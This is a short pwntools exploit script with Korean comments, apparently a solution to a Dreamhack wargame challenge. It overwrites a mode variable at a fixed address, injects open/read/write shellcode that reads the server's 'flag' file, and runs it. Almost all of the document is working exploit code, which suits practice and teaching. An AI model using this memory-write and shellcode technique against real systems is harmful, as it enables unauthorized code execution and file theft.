from pwn import *

# 64비트 환경 명시
context(arch='amd64', os='linux')

# 서버 연결
p = remote('host8.dreamhack.games', 23825)
mode_addr = 0x602090 

# 3번 메뉴로 mode 변수를 2(FILTER)로 변경
p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'addr: ', str(mode_addr).encode())
p.sendlineafter(b'value: ', b'2')

# 1번 메뉴로 쉘코드 입력창 진입
p.sendlineafter(b'> ', b'1')

# 'flag' 파일을 직접 읽어서 출력하는 ORW 쉘코드 생성
# 64비트 open, read, write 어셈블리를 자동 생성해준다.
shellcode = asm(
    shellcraft.open('flag') + 
    shellcraft.read('rax', 'rsp', 100) + 
    shellcraft.write(1, 'rsp', 100)
)


p.sendafter(b'shellcode: ', shellcode)

# 2번 메뉴로 ORW 쉘코드 실행
p.sendlineafter(b'> ', b'2')

# 결과 확인 
p.interactive()